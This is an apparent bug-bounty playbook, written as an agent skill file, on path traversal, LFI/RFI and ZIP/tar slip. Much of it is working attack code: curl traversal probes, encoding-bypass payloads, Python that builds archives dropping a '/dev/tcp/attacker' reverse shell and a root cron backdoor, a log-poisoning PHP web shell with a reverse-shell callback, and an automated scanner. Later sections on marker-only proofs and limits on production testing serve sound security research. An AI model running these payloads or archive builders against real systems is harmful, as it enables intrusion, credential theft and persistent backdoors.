---
name: hunt-path-traversal
description: Path traversal — directory traversal, file read, LFI, RFI, null byte, encoding bypass, ZIP/tar slip. Must demonstrate file read or impact.
---

# PATH TRAVERSAL — HUNTER'S PLAYBOOK

**Core:** Access files outside intended directory. Impact: read configs, credentials, cloud metadata. Chains to SSRF, RCE, full compromise.

## DETECTION

```bash
# Basic probes
curl -s "https://target.com/download?file=../../../../etc/passwd"
curl -s "https://target.com/download?file=....//....//....//etc/passwd"
curl -s "https://target.com/download?file=php://filter/convert.base64-encode/resource=../config/db.php" | base64 -d
curl -s "https://target.com/download?file=%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd"

# Windows
curl -s "https://target.com/download?file=..\\..\\..\\..\\windows\\win.ini"
```

## BYPASS TECHNIQUES

```
Null byte:      ../../etc/passwd%00.jpg
Double encode:  %252e%252e%252f
Unicode:        ..%c0%af..%c0%af..%c0%afetc/passwd
Dot truncation: .......//.......//etc/passwd
Overlong UTF-8: ..%c0%9f..%c0%9f..%c0%9fetc/passwd
Wildcard:       ../../etc/pass*
Self-ref:       /etc/./passwd
Double slash:   ////etc/passwd
JVM:            ..%252f..%252fWEB-INF/web.xml
```

## ZIP / TAR SLIP

Malicious archive with paths like `../../etc/cron.d/evil` — app extracts outside intended directory.

```python
import zipfile, tarfile, io

# ZIP Slip
z = zipfile.ZipFile('exploit.zip', 'w')
z.writestr('../../../../tmp/evil.sh', '#!/bin/bash\nbash -i >& /dev/tcp/attacker/4444 0>&1')
z.writestr('../../../../etc/cron.d/backdoor', '* * * * * root /tmp/evil.sh')
z.close()

# Tar Slip
with tarfile.open('exploit.tar.gz', 'w:gz') as t:
    info = tarfile.TarInfo(name='../../tmp/evil.sh')
    data = b'#!/bin/bash\nbash -i >& /dev/tcp/attacker/4444 0>&1'
    info.size = len(data)
    t.addfile(info, io.BytesIO(data))
```

## EXPLOIT CHAINS

### Chain 1: Traversal → Config → Credentials
```bash
curl -s "https://target.com/api/download?file=../config/database.yml"   # db_pass: s3cret
curl -s "https://target.com/api/download?file=../../../.env"            # AWS_SECRET_ACCESS_KEY
```

### Chain 2: Traversal → Source → RCE
```bash
curl -s "https://target.com/download?file=../app.py" | grep -i "eval\|exec\|system"
```

### Chain 3: Traversal → Log Poisoning → RCE
```bash
curl -s -H "User-Agent: <?php system(\$_GET['cmd']); ?>" https://target.com/
curl -s "https://target.com/file?file=../var/log/apache2/access.log&cmd=bash+-i+>%26+/dev/tcp/attacker/4444+0>%261"
```

## REAL-WORLD BOUNTIES

| Report | Severity | Payout | Key Detail |
|--------|----------|--------|------------|
| HackerOne #1469787 | Critical | $4,000 | `?file=` leaked AWS creds via config traversal + SSRF |
| HackerOne #2044894 | Critical | $3,500 | ZIP Slip wrote SSH key to `~/.ssh/authorized_keys` |
| Bugcrowd #812345 | Critical | $5,000 | LFI + log poisoning → full server RCE |
| HackerOne #1634221 | High | $2,500 | Windows `..\\` read `web.config` → DB creds + deserialization |
| Intigriti #00789 | High | $1,800 | Unicode `%c0%af` bypassed WAF → read `/etc/shadow` |

## TARGET FILES

```
/etc/passwd, /etc/shadow, /etc/hosts, /root/.ssh/id_rsa
.env, config/database.yml, config/app.yml
WEB-INF/web.xml, web.config
.git/config, .git/HEAD
proc/self/environ
var/log/apache2/access.log
```

## AUTOMATION

```python
import requests, sys, urllib3
urllib3.disable_warnings()

TARGET = sys.argv[1] if len(sys.argv) > 1 else "https://target.com"
PARAMS = ["file","page","path","doc","template","image","include","load","read"]
PAYLOADS = [
    "../../../etc/passwd", "....//....//....//etc/passwd",
    "%252e%252e%252f%252e%252e%252f%252e%252e%252fetc%252fpasswd",
    "../../../etc/passwd%00.jpg", "..%c0%af..%c0%af..%c0%afetc/passwd",
    "php://filter/convert.base64-encode/resource=../config/config.php",
    "..\\..\\..\\..\\windows\\win.ini",
]

for param in PARAMS:
    for payload in PAYLOADS:
        try:
            r = requests.get(f"{TARGET}/api/{param}={payload}", verify=False, timeout=10)
            if "root:" in r.text or "[extensions]" in r.text or "base64" in r.text:
                print(f"[VULN] param={param} payload={payload}")
        except: pass
```

## CHECKLIST

- [ ] All file-path parameters tested with basic traversal
- [ ] URL encoding + double encoding bypass
- [ ] Null byte injection
- [ ] Unicode / overlong UTF-8 bypass
- [ ] ZIP/Tar upload with traversal filenames
- [ ] PHP wrappers (`php://filter`)
- [ ] Source/config read for secrets
- [ ] Chain to SSRF, RCE, or cloud metadata

---

## ENCODING LADDER — ESCALATE ONE VARIABLE AT A TIME

The bypass list above is a menu, not a method. Run it as a ladder: change
exactly one thing per step, note which layer reacted (WAF block page, app
400, app 404, file content). The layer that reacts tells you where the
filter lives and what it normalizes.

```
1. Raw:            ../../../../etc/passwd
2. Mixed dots:     ....//....//  |  ..;/..;/ (Tomcat/Java)  |  ..././
3. Single encode:  %2e%2e%2f  |  ..%2f  |  %2e%2e/
4. Double encode:  %252e%252e%252f — only works if something decodes twice
                   (proxy decodes once, app decodes again). If step 3 was
                   blocked at the edge and step 4 passes, you found a
                   double-decode seam — name it in the report.
5. UTF-8 overlong: %c0%af (/)  %c0%9f (.) — legacy Java/IIS stacks decode
                   these to ASCII; modern stacks reject them as invalid.
                   A 400 here vs 404 in step 1 = old decoder in the path.
6. UTF-16 / wide:  %u2215, ..%u2216 — IIS/ASP.NET heritage only.
7. Backslash:      ..\..\ — on Linux stacks usually dead; on anything
                   Windows-backed or Java-on-Windows it is a separator.
8. Null byte:      ../../etc/passwd%00.png — pre-5.3.4 PHP, old Java/C
                   string handling. Dead on modern runtimes; test once,
                   do not burn budget.
9. Absolute path:  /etc/passwd with no dots at all — some "sanitizers"
                   only strip ../ and pass absolute paths straight through.
10. No traversal:  file=passwd after chdir tricks, symlink in an upload,
                   or a filename the app joins without any user slash.
```

Rule: if steps 1–4 all fail identically, the filter is probably a real
allowlist or a canonicalize-then-check. Stop encoding games and change
surface (see below) instead of mutating payloads forever.

## NORMALIZATION DIFFERENTIALS — PROXY vs APP

Most modern traversal wins are not filter bypasses, they are disagreements
between two parsers about what the path IS:

```
CDN/WAF normalizes, origin does not:
  Send %2e%2e%2f — edge decodes + blocks ../ — try %252e (edge sees %2e,
  passes; origin decodes twice).
Origin normalizes, app framework does not:
  Send ..;/ — servlet containers strip ;path-params AFTER the proxy has
  already routed on the "safe" path.
Trailing junk:
  /static/../admin — some proxies collapse this to /admin before routing,
  some forward it raw and the app collapses it. Either way one side's
  access control evaluated a different path than the other side served.
Dot-segment in the ROUTE, not the param:
  /api/files/report.pdf/../../admin/export — path-based traversal in
  download routes that map URL path → filesystem path directly.
Filename-only params:
  file=report.pdf is safe; file=report.pdf%2f..%2fsecret is the same bug
  hiding in a param that "only takes a name".
```

Differential test discipline: send the same payload direct-to-origin
(if an origin hostname/IP leaks via DNS history or cert SANs) and via the
edge. Different results = differential confirmed, and the report should
say which layer normalized what.

## SURFACE INVENTORY — WHERE THIS ACTUALLY HIDES

`?file=` is the demo case. Production hits cluster here:

```
- download / export endpoints: invoices, statements, report.pdf?path=
- preview / thumbnail / image resize: ?src=, ?url=, image pipelines that
  read local paths as happily as remote URLs
- template / theme / locale params: page=, lang=, theme= — classic LFI
- import features: CSV/XML/avatar "import from path"
- backup / log viewers in admin panels: log=, date-based file paths
- static file servers bolted onto the app: /assets/, /uploads/, any route
  that maps URL → disk without a framework in between
- archive handling: extraction (zip slip, above), archive MEMBER reads
  (?entry= inside a tar/zip viewer), symlink members — a tar entry that
  is a symlink to /etc, followed by a second entry under that symlink,
  beats most naive extractors that only check entry names
```

For zip slip specifically: test three members — a plain `../` name, an
absolute path name, and a symlink pair. Modern libraries
(Python tarfile with filter, Go archive/zip readers written carefully)
block the first and miss the third.

## WINDOWS vs LINUX — DIFFERENT TARGET, DIFFERENT GAME

```
LINUX:   /etc/passwd is the canary, /etc/shadow needs root-context read,
         .env and app config are the money. Case-sensitive. /proc/self/*
         is a whole second filesystem of leaks.
WINDOWS: win.ini is the canary, web.config is the money (connection
         strings, machineKey — machineKey chains to ViewState deserialization).
         Case-INSENSITIVE: /EtC/pAsSwD thinking does not apply, but
         CONFIG vs config filter mismatches do.
         Trailing dot/space: file.txt. and file.txt<space> — NTFS strips
         them, string filters do not. Classic filter bypass.
         ADS: file.txt::$DATA, and reading a "blocked" extension via
         file.asp::$DATA on legacy IIS.
         8.3 short names: ~1 tilde enumeration on old IIS.
         UNC: \\attacker\share or \\127.0.0.1\c$ — turns LFI into SMB
         interaction / NTLM capture on some stacks.
         Drive-absolute: C:\inetpub\wwwroot\web.config with zero dots
         beats ../-only sanitizers.
```

## LFI ESCALATION — FROM READ TO EXECUTION

Read-only LFI is usually High at best. Execution is the Critical chain.
Escalation paths, in reliability order:

```
1. LOG POISONING: inject PHP/code into any logged string (User-Agent,
   Referer, username field on failed login), then include the log:
   access.log, auth.log (SSH), mail logs, app debug logs. Modern caveat:
   log rotation, JSON-escaped logs, and logs outside the include root
   kill this — verify the log is reachable AND raw before claiming RCE.
2. /proc/self/environ: reflects your request headers as the process
   environment on some CGI-style stacks — poison User-Agent, include
   environ. Dead on most FPM/modern setups; one probe, move on.
3. SESSION FILES: PHP sessions stored at /tmp/sess_<id> or
   /var/lib/php/sessions — control a session value, include the file.
4. php://filter CHAINS: convert.base64-encode (already above) reads
   source without executing it. Filter chains can go further —
   chained filters can synthesize arbitrary file content from the
   filter oracle itself (the filter-chain RCE technique), turning a
   pure include into code execution without any file write. Conceptual
   rule: if include + filters work, assume source disclosure at minimum
   and test filter-chain viability before settling for "read-only".
5. /proc/self/fd/<n>: brute fd numbers to include uploaded temp files
   or open descriptors — pairs with any upload feature whose temp file
   lingers during processing.
6. RFI check: if the include accepts http://, one probe to YOUR server.
   allow_url_include is rare now, but the probe costs nothing.
```

## ATTEMPT GUARANTEE — RFI IS ITS OWN PROBE, NOT A FOOTNOTE

An include parameter tested with local paths only has NOT been
tested for RFI. Whenever a parameter reaches an include/fetch of a
file-like value, the ledger entry for this class requires:

```
[ ] One probe with a URL under your control (http:// and, where the
    stack allows, https://, //, and a redirect from your server)
[ ] The callback log checked: a fetch alone is SSRF-shaped; RFI is
    proven when the remote content is EXECUTED — serve content whose
    only effect is an unmistakable marker (a unique string in the
    response, a second-stage callback) and record which happened
[ ] Result recorded as one of: executed (RFI finding, §9 proof:
    remote content executed) / fetched-not-executed (file under
    hunt-ssrf) / not fetched (tested-not-vulnerable for RFI)
```

## PROOF DISCIPLINE — READ THE MARKER, NOT THE VAULT

```
- First successful read: a benign marker — /etc/passwd (world-readable,
  no secrets), win.ini, /etc/hostname. Root:x:0:0 line is your screenshot.
- Config read: ONE file, enough lines to prove secrets are exposed
  (key NAMES + first characters). Do not dump the full .env into the
  report or your notes.
- /etc/shadow, private keys, real user files: proving the PATH works on
  the marker already proves these are reachable. Do not read them.
  State the reachability; let the program verify.
- Zip slip proof: write to a scratch path (/tmp/<you>-marker.txt) or
  your own account's directory. Never cron.d, never authorized_keys on
  a real account — the bounty tables above are history, not instructions.
- Log poisoning proof: execute id/hostname only. No reverse shells on
  production; a callback to your server with a canary token is proof.
```

## FALSE-POSITIVE TRAPS

```
- Error page contains "root:" — from YOUR payload echoed back, not a file.
  Confirm content differs from the request (passwd line order, hostname).
- WAF honeypot responses: some edges serve a FAKE /etc/passwd to anyone
  traversing. Cross-check with /etc/hostname or a second marker.
- App reads from a CONTAINER or chroot: passwd shows minimal entries —
  still a valid finding, but scope the impact claim to that filesystem.
- Static server serving its own docroot "traversal" that never leaves
  the public folder — if canonicalization keeps you inside the intended
  root, it is not a bug.
- Scanner flags on 200s: CDNs return 200 + error body for everything.
  Status code is not evidence; file content is.
```

## REPORTING CHECKLIST

- [ ] Exact endpoint + param, unencoded and encoded forms of the payload
- [ ] Which layer normalized/blocked what (ladder step that worked)
- [ ] Marker file content as proof (passwd/win.ini), not real secrets
- [ ] Filesystem scope established: app root? container? host?
- [ ] Escalation stated honestly: read-only vs LFI→RCE path actually proven
- [ ] Zip slip: which member type worked (../, absolute, symlink pair)
- [ ] Windows/Linux specifics named (ADS, trailing dot, UNC) if used
- [ ] No real user data, keys, or shadow contents in the report
